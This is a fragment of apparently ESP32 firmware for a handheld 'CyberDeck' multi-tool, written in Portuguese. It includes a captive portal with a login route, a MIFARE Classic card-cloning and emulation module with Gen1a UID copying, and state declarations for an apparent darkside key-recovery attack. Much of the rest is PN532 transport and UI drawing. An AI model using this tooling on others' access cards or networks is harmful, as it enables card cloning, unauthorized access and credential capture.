enum { PS_LIVRE = 0, PS_CABECALHO, PS_CORPO, PS_ENVIANDO };
struct SessaoPortal {
  WiFiClient cli;
  uint8_t estado = PS_LIVRE;
  int8_t painel = -1;
  bool post = false, rotaLogin = false, ehSucesso = false, pedidoLido = false;
  uint16_t conteudoLen = 0, corpoN = 0, linhaN = 0;
  uint16_t pos = 0, tam1 = 0, tam2 = 0;
  const char *r1 = nullptr, *r2 = nullptr;
  bool f1 = false, f2 = false;
  uint32_t inicio = 0, marca = 0;
  char caminho[24] = {};
  char linha[96] = {};
  char corpo[260] = {};
  char site[24] = {};
};
static SessaoPortal sessoes[PORTAL_MAX_SESSOES];
static const char PORTAL_OK[] PROGMEM =
  "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n"
  "<!doctype html><html lang=\"pt-BR\"><meta charset=\"utf-8\"><meta name=\"viewport\" content=\"width=device-width,initial-scale=1\"><title>Conexão liberada</title>"
  "<style>body{font:16px/1.5 -apple-system,system-ui,Arial,sans-serif;background:#edf1f5;color:#303640;max-width:350px;margin:40px auto;padding:16px}main{background:#fff;border:1px solid #ccd2d8;padding:28px;border-radius:8px}p{color:#667}</style>"
  "<main><h1>Conexão liberada</h1><p>Você está conectado à rede. Já pode fechar esta janela.</p></main></html>";
static const char PORTAL_REDIRECT[] PROGMEM =
  "HTTP/1.1 302 Found\r\nLocation: http://192.168.4.1/\r\nCache-Control: no-store\r\nConnection: close\r\nContent-Length: 0\r\n\r\n";

struct EventoAp { uint8_t mac[6]; uint8_t conectou; uint32_t ms; };
static const uint8_t MAX_EVENTOS_AP = 8;
static EventoAp eventosAp[MAX_EVENTOS_AP];
static_assert(sizeof(eventosAp) <= 128, "buffer de eventos do AP excede 128 bytes");
static uint8_t eventoPos = 0, eventoQtd = 0;
static portMUX_TYPE eventosMux = portMUX_INITIALIZER_UNLOCKED;
static volatile bool apSujo = false;

static bool temNfc() {                                 // PN532 em I2C, endereco 0x24
  static bool ini = false; if (!ini) { Wire.begin(8, 9, 400000); Wire.setTimeOut(20); ini = true; }
  Wire.beginTransmission(0x24); return Wire.endTransmission() == 0;
}
static bool nfcOk = false; static nfcp::Filtro nfcFiltro = nfcp::TODAS;
static bool nfcCarregado = false, nfcApagando = false; static const char *nfcErro = "";

// ---------- modulo NFC: MIFARE Classic para clonar; Ultralight/NTAG para ler NDEF.
// Escanear -> le UID + todos os setores (chaves publicas) -> guarda no anel.
// Tocar no guardado -> pergunta se quer clonar -> encosta o destino -> grava e confere.
// Destino magico (Gen1a): copia UID + chaves + dados. Destino comum: copia os dados, UID fica o dele.
enum { NFC_MAX_GUARDADOS = 6, NFC_MAX_SETORES = 40, NFC_POR_PAG = 3 };
struct NfcGuardado {
  nfcp::Cartao c;
  uint8_t *dump;                            // ps_malloc: blocos * 16 bytes (copia fiel do cartao)
  uint16_t blocos, paginas; uint8_t setoresTotal, setoresOk; uint32_t quando;
  uint8_t chave[NFC_MAX_SETORES][6];        // chave que autentica cada setor (origem)
  uint64_t tipoB;                           // bit s = a chave do setor s e' Key B (senao Key A)
};
static NfcGuardado nfcGuardados[NFC_MAX_GUARDADOS];
// --- nomes (renomear): guardados em NVS por hash do UID (NFC) / endereco (IR); nao mexe nos dumps ---
static char renomearBuf[33] = ""; static uint32_t renomearHash = 0;
static uint32_t fnv1a(const uint8_t *b, int n) { uint32_t h = 2166136261u; for (int i = 0; i < n; i++) { h ^= b[i]; h *= 16777619u; } return h; }
static uint32_t nfcHash(const NfcGuardado &g) { char u[30]; nfcp::hex(g.c, u); return fnv1a((const uint8_t *)u, (int)strlen(u)); }
static uint32_t irHash(const irstore::Captura &c) { uint8_t b[5] = {c.tipo, (uint8_t)(c.endereco >> 8), (uint8_t)c.endereco, c.comando, c.n}; return fnv1a(b, 5); }
static void nomeGet(uint32_t h, char *out, size_t cap) { out[0] = 0; if (!h) return; Preferences p; if (p.begin("nomes", true)) { char k[12]; snprintf(k, sizeof k, "%08X", (unsigned)h); String s = p.getString(k, ""); p.end(); snprintf(out, cap, "%s", s.c_str()); } }
static void nomeSet(uint32_t h, const char *v) { if (!h) return; Preferences p; if (p.begin("nomes", false)) { char k[12]; snprintf(k, sizeof k, "%08X", (unsigned)h); if (v && v[0]) p.putString(k, v); else p.remove(k); p.end(); } }
static uint8_t nfcPos = 0, nfcQtd = 0;      // anel: nfcPos = proximo a escrever; ordem 0 = mais novo
static int nfcIndicePorOrdem(int ordem) { if (ordem < 0 || ordem >= nfcQtd) return -1; return (nfcPos + NFC_MAX_GUARDADOS - 1 - ordem) % NFC_MAX_GUARDADOS; }
static int paginasNfc() { return max(1, ((int)nfcQtd + NFC_POR_PAG - 1) / NFC_POR_PAG); }

enum NfcModo : uint8_t { NM_PARADO, NM_ESCANEA, NM_LENDO, NM_ALVO, NM_GRAVANDO, NM_EMULA, NM_GRAVA_NTAG, NM_UID };
enum NfcSub : uint8_t {
  S_SAM, S_SAM_R, S_TENTA, S_TENTA_R, S_POLLA, S_POLLA_R, S_POLLB, S_POLLB_R, S_RESTORE, S_RESTORE_R, // busca de cartao (A/B)
  L_AUTH, L_AUTH_R, L_READ, L_READ_R, L_POLL, L_POLL_R,                         // leitura dos setores (origem)
  C_MAGIA, C_MAGIA_R, C_MWRITE, C_MWRITE_R, C_MVERIF, C_MVERIF_R,               // destino magico (Gen1a)
  C_AUTH, C_AUTH_R, C_WRITE, C_WRITE_R, C_VAUTH, C_VAUTH_R, C_VREAD, C_VREAD_R, C_POLL, C_POLL_R,
  CAMPO_OFF, CAMPO_OFF_R, CAMPO_ON, CAMPO_ON_R,                                            // desliga/religa o campo (acorda cartao HALT)
  D_POLL, D_POLL_R, D_CRC_OFF, D_CRC_OFF_R, D_AUTH, D_AUTH_R, D_TXBITS, D_TXBITS_R,
  D_SEND, D_SEND_R, D_RXBITS, D_RXBITS_R, D_RESTORE, D_RESTORE_R, D_COMPUTE, C_RESTORE, C_RESTORE_R,
  U_READ, U_READ_R,
  EM_CFG, EM_CFG_R, EM_INIT, EM_INIT_R, EM_GET, EM_GET_R, EM_SET, EM_SET_R,    // emulacao de cartao (target mode)
  G_POLL, G_POLL_R, G_CC, G_CC_R, G_WRITE, G_WRITE_R, G_VERIFY, G_VERIFY_R    // gravar NDEF em NTAG/Ultralight
};
static NfcSub nfcDepoisCampo = C_POLL;      // estado que segue o ciclo de campo
static uint8_t nfcLeTent = 0;               // novas tentativas de leitura do mesmo bloco
static NfcModo nfcModo = NM_PARADO; static NfcSub nfcSub = S_SAM;
static bool nfcOcioso = true;               // sem comando em voo: nfcTrata decide o proximo
static int nfcSel = -1;                     // indice no anel do cartao escolhido para clonar
static uint32_t nfcSumiu = 0;               // inicio da falta de cartao no meio de uma operacao
static bool nfcMesmo = false;               // esperando destino: encostaram o proprio cartao original
static NfcGuardado nfcLendo = {};           // cartao sendo lido (vira entrada do anel quando termina)
static uint8_t *nfcLendoDump = nullptr;
static uint8_t nfcSetor = 0, nfcCand = 0, nfcBIdx = 0; static uint16_t nfcBloco = 0;
static uint8_t nfcMagiaIdx = 0; static bool nfcMagiaFalhou = false, nfcMagico = false; static uint8_t nfcFalhas = 0;
static uint16_t nfcBlocoW = 0; static uint8_t nfcOrdem[16], nfcOrdemN = 0, nfcOrdemPos = 0, nfcTrailerNovo[16];
static int nfcProgresso = 0; static bool nfcVerificando = false;
static nfcd::CandidatosNfc nfcCandidatos; static uint32_t nfcIniLeitura = 0;
static const int DARK_MAX_CAND = 24, DARK_MAX_SONDAS = 4096, DARK_MAX_NT = 16;
static const uint32_t DARK_MAX_MS = 180000;
struct DarkEstado {
  bool ativo = false, tipoB = false, testando = false;
  uint32_t uid = 0, nt = 0, nr = 0xDEADBEEF, ar = 0xFACECAFE, inicio = 0;
  int fase = -1;
  uint8_t parBase = 0, tentativa = 0, parAtual = 0, ks[8] = {}, par[8] = {};
  uint8_t rxBytes = 0, nack = 0, mudancasNt = 0;
  bool falhaFinal = false; uint16_t sondas = 0; char erro[80] = {};
};
static DarkEstado dark; static bool nfcRaw = false;
static volatile uint8_t darkCancela = 0; static volatile bool darkCalculando = false; static volatile int darkResultado = 0;
static uint8_t darkCandidatas[24][6]; static int darkCandidata = 0;
static bool nfcResOk = false, nfcResUid = false; static char nfcResTitulo[24], nfcResDetalhe[120];
static nfcp::Cartao nfcDestino = {};
static uint8_t nfcEmUid[3] = {}; static char nfcEmUidTxt[12] = ""; static uint32_t nfcEmApdus = 0;
static bool nfcEmFalha = false;
static int nfcEmArquivo = 0; static uint8_t nfcEmResp[128]; static int nfcEmRespN = 0;
static int nfcEmOrdem = 0;              // 0..nfcQtd-1 = cartao salvo (ordem do anel); nfcQtd = UID padrao
static uint16_t nfcDadosPag = 0;        // pagina do visualizador de dados (4 linhas de 16 bytes)
static uint8_t nfcEmNdef[1024]; static uint16_t nfcEmNdefLen = 0;
static bool nfcEmNdefDeCartao = false;   // NDEF veio do dump do cartao salvo/importado
static char nfcNtagUrl[96] = "https://www.google.com";
static char nfcNtagTexto[96] = "CyberDeck NFC";
enum NtagModo : uint8_t { NTAG_URL, NTAG_TEXTO, NTAG_VCARD };
static NtagModo nfcNtagModo = NTAG_URL;
static char nfcVcardNome[48] = "CyberDeck";
static char nfcVcardTel[32] = "+55 11 99999-0000";
static char nfcVcardEmail[48] = "contato@cyberdeck.local";
static char nfcUidTxt[9] = "DEADBEEF";
static uint8_t nfcUidNovo[4] = {0xDE, 0xAD, 0xBE, 0xEF};
static uint8_t nfcUidBloco[16] = {};
static nfcp::Cartao nfcUidOrigem = {};
static uint8_t nfcNtagTlv[260]; static uint16_t nfcNtagLen = 0, nfcNtagPaginas = 0, nfcNtagPag = 0;
static nfcp::Cartao nfcNtagCard = {};
static Tela nfcResultaPara = NFC;
static void nfcCancelaOp(); static void nfcIniciaEscaneamento(); static void nfcIniciaAlvo(); static void nfcIniciaEmulacao(); static void nfcIniciaGravarNtag();
static bool nfcEmOp() { return nfcModo != NM_PARADO; }

// transporte PN532 sem travar o loop: nfcPede() enfileira um comando, nfcAnda() ve ACK e
// resposta nos ciclos seguintes e devolve true quando ha resposta (real ou falha sintetizada).
enum NfcEst : uint8_t { NFC_ENVIA, NFC_ACK, NFC_RESP };
static NfcEst nfcEst = NFC_ENVIA;
static uint8_t nfcReq[264], nfcReqN = 0, nfcCmd = 0, nfcTent = 0, nfcR[260], nfcRN = 0; static int8_t nfcStatus = -1;
static uint32_t nfcT = 0, nfcIni = 0;
static bool nfcEscreve(const uint8_t *b, int n) { Wire.beginTransmission(0x24); Wire.write(b, n); return Wire.endTransmission() == 0; }
static bool nfcManda(const uint8_t *d, int n) { uint8_t q[264]; return nfcEscreve(q, nfcp::monta(q, d, n)); }
static int nfcLe(uint8_t *b, int n) { int k = Wire.requestFrom(0x24, n), i = 0; while (i < k && Wire.available()) b[i++] = Wire.read(); return i; }
static void nfcCancela() { static const uint8_t ACK[] = {0, 0, 0xFF, 0, 0xFF, 0}; nfcEscreve(ACK, 6); delay(2); }   // ACK do host aborta o comando
static bool nfcEspera(uint16_t ms) {                 // espera RDY=1 (sem travar: cada consulta tem timeout curto)
  uint32_t t = millis();
  while (millis() - t <= ms) { uint8_t st = 0; if (nfcLe(&st, 1) == 1 && (st & 1)) return true; delay(1); }
  return false;
}
static void nfcLeResto() { uint8_t b[264]; nfcLe(b, sizeof b); }
static void nfcDrena() {                             // consome quadros que ja' estejam prontos
  for (int i = 0; i < 4; i++) { uint8_t st = 0; if (nfcLe(&st, 1) != 1 || !(st & 1)) return; nfcLeResto(); }
}
static void paraNfc() {                              // desliga o campo e nao deixa quadro pendente no modulo
  static const uint8_t CAMPO_OFF[] = {0x32, 0x01, 0x00};
  if (!nfcOk) return;
  if (!nfcOcioso) { nfcCancela(); delay(4); if (nfcEspera(15)) nfcLeResto(); }
  nfcDrena();
  nfcManda(CAMPO_OFF, 3);
  if (nfcEspera(60)) nfcLeResto();                   // ACK do RFConfiguration
  if (nfcEspera(60)) nfcLeResto();                   // resposta D5 33
}
static void nfcPede(uint8_t cmd, const uint8_t *p = nullptr, uint8_t n = 0) {
  nfcReq[0] = cmd; if (n) memcpy(nfcReq + 1, p, n); nfcReqN = n + 1; nfcCmd = cmd; nfcTent = 0; nfcEst = NFC_ENVIA; nfcOcioso = false;
}
static void nfcResposta(const uint8_t *d, int n) {   // comandos com status no 1o byte: InDataExchange/Thru e TgGet/SetData
  if (nfcCmd == 0x40 || nfcCmd == 0x42 || nfcCmd == 0x86 || nfcCmd == 0x8E) {
    nfcStatus = n > 0 ? (int8_t)d[0] : -1; nfcRN = n > 1 ? (uint8_t)min(n - 1, (int)sizeof nfcR) : 0; if (nfcRN) memcpy(nfcR, d + 1, nfcRN);
  } else { nfcStatus = 0; nfcRN = (uint8_t)min(n, (int)sizeof nfcR); if (nfcRN) memcpy(nfcR, d, nfcRN); }
}
static bool nfcPerdeu() {                             // ACK/quadro ruim ou tempo esgotado: tenta o mesmo comando 1x
  if (nfcTent) Serial.printf("nfc: sem ACK/resposta do comando %02X (tentativa %u)\n", nfcCmd, (unsigned)nfcTent + 1);
  nfcCancela(); delay(2); nfcDrena(); nfcEst = NFC_ENVIA; nfcT = millis() + 25;
  bool esperaCampo = nfcCmd == 0x8C || nfcCmd == 0x86;  // target mode: timeout normal sem leitor, re-arma rapido
  if (!esperaCampo && ++nfcTent < 2) return false;
  nfcTent = 0; nfcReqN = 0; nfcStatus = -1; nfcRN = 0; nfcOcioso = true; return true;   // resposta sintetizada de falha
}
static bool nfcAnda(uint32_t m) {
  if (nfcEst == NFC_ENVIA) {
    if (!nfcReqN) return false;
    if ((int32_t)(m - nfcT) < 0) return false;            // espera do retry
    if (!nfcManda(nfcReq, nfcReqN)) { Serial.printf("nfc: escrita I2C falhou cmd %02X\n", nfcCmd); return nfcPerdeu(); }
    nfcEst = NFC_ACK; nfcIni = m; return false;
  }
  uint32_t limite = nfcCmd == 0x8C ? 2500 : nfcCmd == 0x86 ? 3500 : 1000;
  uint8_t b[320], st = 0; if (nfcLe(&st, 1) != 1 || !(st & 1)) { if (m - nfcIni > limite) { if (nfcCmd != 0x8C && nfcCmd != 0x86) Serial.printf("nfc: timeout RDY cmd %02X st=%02X\n", nfcCmd, st); return nfcPerdeu(); } return false; }
  if (nfcEst == NFC_ACK) {
    static const uint8_t CERTO[] = {1, 0, 0, 0xFF, 0, 0xFF};
    int k = nfcLe(b, 7);
    if (k != 7 || memcmp(b, CERTO, 6)) { Serial.printf("nfc: ACK ruim cmd %02X k=%d: %02X %02X %02X %02X %02X %02X %02X\n", nfcCmd, k, b[0], b[1], b[2], b[3], b[4], b[5], b[6]); return nfcPerdeu(); }
    nfcEst = NFC_RESP; return false;
  }
  const uint8_t *d; int nb = nfcLe(b, sizeof b); int n = nfcp::abre(b, nb, nfcCmd, d);
  if (n < 0) { Serial.printf("nfc: quadro ruim cmd %02X nb=%d: %02X %02X %02X %02X %02X %02X %02X %02X\n", nfcCmd, nb, b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]); return nfcPerdeu(); }
  nfcEst = NFC_ENVIA; nfcTent = 0; nfcReqN = 0; nfcOcioso = true; nfcResposta(d, n); return true;
}
// comando serial "NFC": niveis dos fios, busca I2C e modo serial (HSU), nas duas ordens dos fios
static void diagNfc() {
  Wire.end();
  for (int p : {8, 9}) {                               // resistor do modulo vence o interno (~45k)
    pinMode(p, INPUT_PULLDOWN); delay(5); int b = digitalRead(p); pinMode(p, INPUT_PULLUP); delay(5); int c = digitalRead(p);
    Serial.printf("IO%d: %s\n", p, b ? "puxado para cima (modulo ligado neste fio)" : c ? "solto (nada puxa este fio)" : "preso em GND");
  }
  for (int baixa : {8, 9}) {                           // um fio em GND nao pode derrubar o outro
    int le = 17 - baixa; pinMode(8, INPUT_PULLUP); pinMode(9, INPUT_PULLUP); delay(5); int antes = analogReadMilliVolts(le);
    pinMode(baixa, OUTPUT_OPEN_DRAIN); digitalWrite(baixa, LOW); delay(5); int depois = analogReadMilliVolts(le); pinMode(baixa, INPUT_PULLUP);
    Serial.printf("IO%d em GND: IO%d foi de %d para %d mV%s\n", baixa, le, antes, depois, depois < antes / 2 ? " <- fios em curto entre si" : "");
  }
  for (int inv : {0, 1}) {
    int sda = inv ? 9 : 8, scl = inv ? 8 : 9, n = 0;
    Wire.begin(sda, scl, 100000); Wire.setTimeOut(50);
    for (int volta = 0; volta < 2; volta++) for (int e = 8; e < 0x78; e++) { Wire.beginTransmission(e); if (Wire.endTransmission() == 0) { Serial.printf("I2C SDA=IO%d SCL=IO%d: achou 0x%02X\n", sda, scl, e); n++; } }
    if (!n) Serial.printf("I2C SDA=IO%d SCL=IO%d: nada\n", sda, scl);
    Wire.end();
  }
  static const uint8_t PEDE[] = {0x55, 0x55, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0x02, 0xFE, 0xD4, 0x02, 0x2A, 0};   // GetFirmwareVersion
  for (int inv : {0, 1}) {
    int rx = inv ? 9 : 8, tx = inv ? 8 : 9, n = 0;
    Serial1.begin(115200, SERIAL_8N1, rx, tx); gpio_ll_od_enable(&GPIO, (gpio_num_t)tx); gpio_pullup_en((gpio_num_t)tx);   // dreno aberto: nao briga com a saida do modulo
    delay(10); while (Serial1.available()) Serial1.read();
    Serial1.write(PEDE, sizeof(PEDE)); Serial1.flush(); Serial.printf("HSU RX=IO%d TX=IO%d:", rx, tx);
    for (uint32_t t = millis(); millis() - t < 200;) if (Serial1.available() && n < 40) { Serial.printf(" %02X", Serial1.read()); n++; }
    Serial.println(n ? "" : " nada"); Serial1.end(); gpio_ll_od_disable(&GPIO, (gpio_num_t)tx);
  }
  Wire.begin(8, 9, 400000); Wire.setTimeOut(20); nfcOk = temNfc(); Serial.printf("nfc %d\n=== FIM ===\n", nfcOk);
}

// ---------- desenho
// ---------- Olho (sprite animado, substitui caveira)
static uint16_t OLHO_PAL[5] = {0, 0, 0, 0, 0}, OLHO_PAL_OP70[5], OLHO_PAL_FALTA[5];
static void iniciaPaletasOlho() {
  static bool pronto = false; if (pronto) return; pronto = true;
  OLHO_PAL[1] = cor(0x2B303A); OLHO_PAL[2] = cor(0xA39D8C); OLHO_PAL[3] = cor(0xE9E4D6); OLHO_PAL[4] = cor(0xFF3347);
  for (int i = 1; i < 5; i++) OLHO_PAL_OP70[i] = mistura(OLHO_PAL[i], FUNDO, 77);   // ~70% opaco
  OLHO_PAL_FALTA[1] = cor(0x20242A); OLHO_PAL_FALTA[2] = cor(0x45413A); OLHO_PAL_FALTA[3] = cor(0x6B6758); OLHO_PAL_FALTA[4] = cor(0x5C3842);
}
// renderiza o olho. div=2 amostra em 60x30. op100 < 100 usa paleta pré-calculada 70%.
static void olho(int x, int y, int k, Humor h, uint32_t ms, int div = 1, int op100 = 100) {
  iniciaPaletasOlho();
  int W = 120 / div, H = 60 / div;
  if (h == FELIZ) {
    for (int i = (int)(W * 0.14f); i < (int)(W * 0.86f); i++) {
      int dx = i - W/2; int dy = (int)lroundf(-H * 0.18f * expf(-dx * dx * 3.0f / (W * W)));
      for (int th = 0; th < 3; th++) bloco(x + i * k, y + (H/2 + 2 + dy + th) * k, k, k, cor(0xFF3347));
    }
    return;
  }
  uint8_t frame = h == NORMAL ? olhoFrame(ms) : 0;
  rle::Cursor cursor; rle::inicia(cursor, OLHO_RLE + OLHO_RLE_OFFSET[frame], OLHO_RLE_OFFSET[frame + 1] - OLHO_RLE_OFFSET[frame]);
  const uint16_t *pal = h == FALTA ? OLHO_PAL_FALTA : (op100 < 100 ? OLHO_PAL_OP70 : OLHO_PAL);
  for (int j = 0; j < 60; j++) for (int i = 0; i < 120; i++) {
    uint8_t v; if (!rle::proximo(cursor, v)) return;
    if (j % div || i % div || !v) continue;
    bloco(x + (i/div) * k, y + (j/div) * k, k, k, pal[v]);
  }
  if (h == BUSCA) {
    float ang = ms / 300.0f;
    int px_ = x + (int)lroundf(W/2.0f + cosf(ang) * W/8.0f) * k;
    int py_ = y + (int)lroundf(H/2.0f + sinf(ang) * H/8.0f) * k;
    bloco(px_, py_, k*2, k*2, cor(0xFF3347));
  }
  if (h == FALTA) bloco(x + (int)(W * 0.08f) * k, y + (H/2) * k, (int)(W * 0.84f) * k, k, OLHO_PAL[2]);
}

static void moldura(Ret r, uint16_t c) {               // contorno 2px dentro do retangulo (realce de foco)
  bloco(r.x, r.y, r.w, 2, c); bloco(r.x, r.y + r.h - 2, r.w, 2, c);
  bloco(r.x, r.y, 2, r.h, c); bloco(r.x + r.w - 2, r.y, 2, r.h, c);
}
static void acao(Ret r, const char *s, int id, uint16_t c, bool ativo = true) {
  // Modelo A: borda osso escuro, press invertido (fundo osso branco, texto preto)
  bool ap = ativo && apertado == id; chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : ativo ? MUDO : BORDA);
  centro(F_G, s, r.x + r.w / 2, r.y + (r.h - 17) / 2, ap ? FUNDO : ativo ? TEXTO : APAGADO); if (ativo) botoes.push_back({r, id});
}
static void borda(int x, int y, int w, int h, uint16_t c) { bloco(x, y, w, 1, c); bloco(x, y + h - 1, w, 1, c); bloco(x, y, 1, h, c); bloco(x + w - 1, y, 1, h, c); }
// Cabeçalho fino do protótipo: "< VOLTAR  Título" + hairline em y16, com área de toque de voltar generosa.
static void cabP(const char *s, const char *dir = nullptr) {
  bool ap = apertado == B_VOLTA;
  escreve(F_G, "<", 12, 1, ap ? TEXTO : MUDO); escreve(F_P, "VOLTAR", 24, 3, ap ? TEXTO : MUDO);
  int tmax = dir ? 308 - 70 - largura(F_P, dir) - 12 : 232;
  escreve(F_G, s, 70, 0, TEXTO, tmax);
  if (dir) direita(F_P, dir, 308, 3, MUDO);
  bloco(12, 16, 296, 1, BORDA);
  botoes.push_back({{0, 0, 120, 20}, B_VOLTA});   // faixa esquerda; lado direito livre p/ ícones
}
// ---- bateria: divisor R1=R2 do B+ da celula no IO4 (= A5 no header ANALOG, ADC1).
// Sem o divisor soldado, a leitura cai fora da faixa e mostra "--".
static const int BAT_PIN = 4;
static const float BAT_MULT = 2.0f;                    // (R1+R2)/R2 com R1=R2 (47k/47k ou 100k/100k)
static int bateriaMv() {                               // tensao estimada da celula, mV (mediana de 5)
  int v[5]; for (int &a : v) a = analogReadMilliVolts(BAT_PIN); std::sort(v, v + 5);
  return (int)lroundf(v[2] * BAT_MULT);
}
static uint32_t bateriaDecorrido() {
  if (!batAtivo || batPendente) return 0;
  return bat::decorrido(batBaseS, batRtcInicioUs, esp_rtc_get_time_us());
}
static void bateriaSalva(bool intencional = false) {
  Preferences pf; pf.begin("autonomia", false); pf.putUChar("v", 2); pf.putBool("cal", batAtivo); pf.putULong("ini", batInicioS);
  pf.putULong("base", batBaseS); pf.putBytes("hist", &batCal, sizeof batCal); pf.putBool("off", intencional); pf.putBool("pen", batPendente);
  if (intencional) pf.putULong64("rtc", esp_rtc_get_time_us());
  if (batAtivo && !batPendente) pf.putULong("ult", batUltimaS); pf.end();
}
static void bateriaCheckpoint(bool intencional = false) {
  if (!batPendente) batUltimaS = bateriaDecorrido(); bateriaSalva(intencional);
}
static void bateriaIniciaCiclo() {
  batAtivo = true; batPendente = false; batInicioS = millis() / 1000; batBaseS = batUltimaS = 0; batRtcInicioUs = esp_rtc_get_time_us(); bateriaSalva();
}
static void bateriaFechaPendente(bool valida) {
  if (batAtivo && batPendente && valida) batMediaS = bat::registra(batCal, batUltimaS);
  batAtivo = false; batPendente = false; batBaseS = 0; bateriaSalva();
}
static int bateriaPct() {                              // tensao se houver divisor; senao, tempo calibrado
  int mv = bateriaMv();
  if (mv < 2500 || mv > 4500) return bat::porTempo(batAtivo && !batPendente, batMediaS, bateriaDecorrido());
  static const struct { int mv, pct; } C[] = {{3000,0},{3300,10},{3600,30},{3700,45},{3800,62},{3900,77},{4000,88},{4100,95},{4200,100}};
  if (mv <= C[0].mv) return 0;
  for (int i = 1; i < 9; i++) if (mv < C[i].mv) return C[i-1].pct + (mv - C[i-1].mv) * (C[i].pct - C[i-1].pct) / (C[i].mv - C[i-1].mv);
  return 100;
}
static texto::Resultado textoQuebradoPalavras(const Fonte &f, const char *s, int x, int y, int maxw, int maxLinhas, int passo, uint16_t c);
static void cabeca(const char *s, uint16_t c, int maxw = 999) { (void)c; (void)maxw; cabP(s); }   // mono: cabeçalho fino (ver cabP)
static void linhaInfo(int y, const char *a, const char *b) { escreve(F_P, a, 12, y, MUDO); direita(F_G, b, 308, y - 1, TEXTO); bloco(12, y + 21, 296, 1, BORDA); }
static void ondas(uint32_t ms) {                       // tres circulos crescendo a partir da caveira
  static float sn[361]; if (!sn[90]) for (int i = 0; i < 361; i++) sn[i] = sinf(i * PI / 720);
  for (int q = 0; q < 2; q++) {                                        // 2 ondas (era 3), ~33% menos CPU no radar
    int r = (ms / 16 + q * 51) % 102 + 20; uint16_t c = mistura(TEXTO, FUNDO, min(235, 89 + r * 255 / 190));
    for (int i = 0; i <= 360; i++) { int a = lroundf(r * sn[i]), b = lroundf(r * sn[360 - i]); for (int X : {160 - a, 160 + a}) for (int Y : {128 - b, 128 + b}) if (Y > 46 && Y < 240) px(X, Y, c); }
  }
}
static const uint16_t L_usb[] = {0x0000, 0x0FF0, 0x0810, 0x0A50, 0x0810, 0x3FFC, 0x2004, 0x2004, 0x2184, 0x2184, 0x2004, 0x2004, 0x2004, 0x2004, 0x3FFC, 0x0000};
static const Icone I_USB = {L_usb, 16, 16};
static uint8_t penLinhas = 0;                         // fios do pendrive: 0 vazio, 1 pendrive, 2 so D-, 3 os dois altos
#include "tela_blackjack.h"
static uint8_t penVista = 0;                          // penLinhas quando a grade da home foi desenhada por ultimo
enum { CARTOES = 6 };                                 // paisagem: mascara a esquerda + grade 2 colunas de cartoes a direita
static Ret cartao(int i) { return {146 + (i % 2) * 88, 8 + (i / 2) * 76, 80, 70}; }
static const uint16_t L_jogos[] = {0x0000, 0x0000, 0x3FFC, 0x7FFE, 0xEFF7, 0xC7DF, 0xEFFF, 0xFFFF, 0xFFFF, 0xF81F, 0xF00F, 0xE007, 0x6006, 0x0000, 0x0000, 0x0000};
static const Icone I_JOGOS = {L_jogos, 16, 16};
static const uint16_t L_mil[] = {0x0000, 0x3FFC, 0x7FFE, 0x6DB6, 0x6DB6, 0x2492, 0x2004, 0x2184, 0x23C4, 0x2184, 0x7FFE, 0x7FFE, 0x3FFC, 0x3FFC, 0x3FFC, 0x0000};
static const Icone I_MIL = {L_mil, 16, 16};
static void desenhaCartao(int i) {
  static const char *N[] = {"Rede", "NFC", "IR", "Pendrive", "Ajustes", "Jogos"}; static const Icone *K[] = {&I_WIFI, &I_NFC, &I_IR, &I_USB, &I_AJUSTES, &I_JOGOS};
  bool pronto = i == 1 ? nfcOk : i == 3 ? penLinhas == 1 : true, ap = apertado == i; Ret r = cartao(i); if (fora(r.x, r.y, r.w, r.h)) return;
  if (i == 3) penVista = penLinhas;
  // Modelo A: borda cinza, ícone osso branco, disponibilidade em verde
  chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : BORDA, 8);
  icone(*K[i], r.x + 24, r.y + 7, 2, ap ? FUNDO : TEXTO);
  centro(F_L, N[i], r.x + 40, r.y + 40, ap ? FUNDO : TEXTO);
  centro(F_P, pronto ? "pronto" : "ausente", r.x + 40, r.y + 55, ap ? FUNDO : pronto ? OK : APAGADO);
}
static void drawOcupacao() {
  char t[64]; bool con = wifiConectado();
  escreve(F_P, "CONEXÃO", 8, 8, MUDO);
  textoQuebradoPalavras(F_G, con ? wifiSsidAtual() : "desconectado", 8, 22, 128, 2, 17, con ? TEXTO : MUDO);
  if (con) {
    snprintf(t, sizeof t, "IP %s", wifiIpAtual()); escreve(F_P, t, 8, 58, TEXTO, 128);
    bool queda = conQueda || (otawifi::modoEstacao && otawifi::estacaoQueda);
    snprintf(t, sizeof t, "%d dBm · %s", (int)WiFi.RSSI(), queda ? "reconectando" : "ok"); escreve(F_P, t, 8, 76, MUDO, 128);
  } else {
    escreve(F_P, procurando ? "buscando redes…" : "abra WI-FI p/ conectar", 8, 58, MUDO, 128);
  }
  bloco(8, 100, 128, 1, BORDA);
  escreve(F_P, "RECURSOS", 8, 106, MUDO);
  int pct = bateriaPct();
  if (pct >= 0) snprintf(t, sizeof t, "BAT ~%d%%", pct); else snprintf(t, sizeof t, "BAT --");
  escreve(F_P, t, 8, 120, pct >= 0 ? TEXTO : APAGADO, 66);
  escreve(F_P, penEstaTravado() ? "PEN trav" : penLinhas == 1 ? "PEN ok" : "PEN --", 74, 120, penLinhas == 1 ? TEXTO : APAGADO, 62);
  escreve(F_P, nfcOk ? "NFC ok" : "NFC --", 8, 136, nfcOk ? TEXTO : APAGADO, 66);
  escreve(F_P, "IR --", 74, 136, APAGADO, 62);
  bloco(8, 154, 128, 1, BORDA);
  escreve(F_P, "OPERAÇÃO", 8, 160, MUDO);
  uint8_t re = reconEstadoHome();
  if (re == 1) snprintf(t, sizeof t, "recon: buscando");
  else if (re == 3) snprintf(t, sizeof t, "recon: %u hosts", reconTotalHosts());
  else snprintf(t, sizeof t, "recon: %s", re == 2 ? "parado" : "inativo");
  escreve(F_P, t, 8, 174, TEXTO, 128);
  penVista = penLinhas;
}
static bool redePassaFiltro(const Rede &r) {
  if (wifiEscolha == 2 && (r.seg == SEG_ABERTA || r.seg == SEG_WEP)) return false;
  if (wifiEscolha == 3 && r.seg != SEG_WPA2 && r.seg != SEG_WPA12 && r.seg != SEG_WPA23) return false;
  if (filtroRedes == 1) return !r.fechada;
  if (filtroRedes == 2) return r.wps;
